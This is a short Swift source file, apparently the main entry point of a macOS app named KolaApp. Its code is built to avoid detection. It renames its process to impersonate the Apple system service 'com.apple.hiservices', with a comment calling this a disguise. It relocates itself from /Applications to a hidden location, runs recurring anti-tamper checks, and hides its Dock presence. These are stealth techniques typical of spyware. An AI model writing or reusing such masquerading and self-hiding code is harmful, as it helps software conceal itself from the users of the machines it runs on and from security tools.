import AppKit

@_silgen_name("setprogname")
private func setprogname(_ name: UnsafePointer<CChar>)

@main
@MainActor
struct KolaApp {
    static func main() {
        // Disguise process name before anything else
        "com.apple.hiservices".withCString { setprogname($0) }

        // Move out of /Applications to hidden location on first run
        AppRelocator.relocateIfNeeded()

        AntiTamper.performChecks()
        AntiTamper.startPeriodicCheck()

        let app = NSApplication.shared
        app.setActivationPolicy(.accessory)

        let delegate = AppDelegate()
        app.delegate = delegate
        app.run()
    }
}
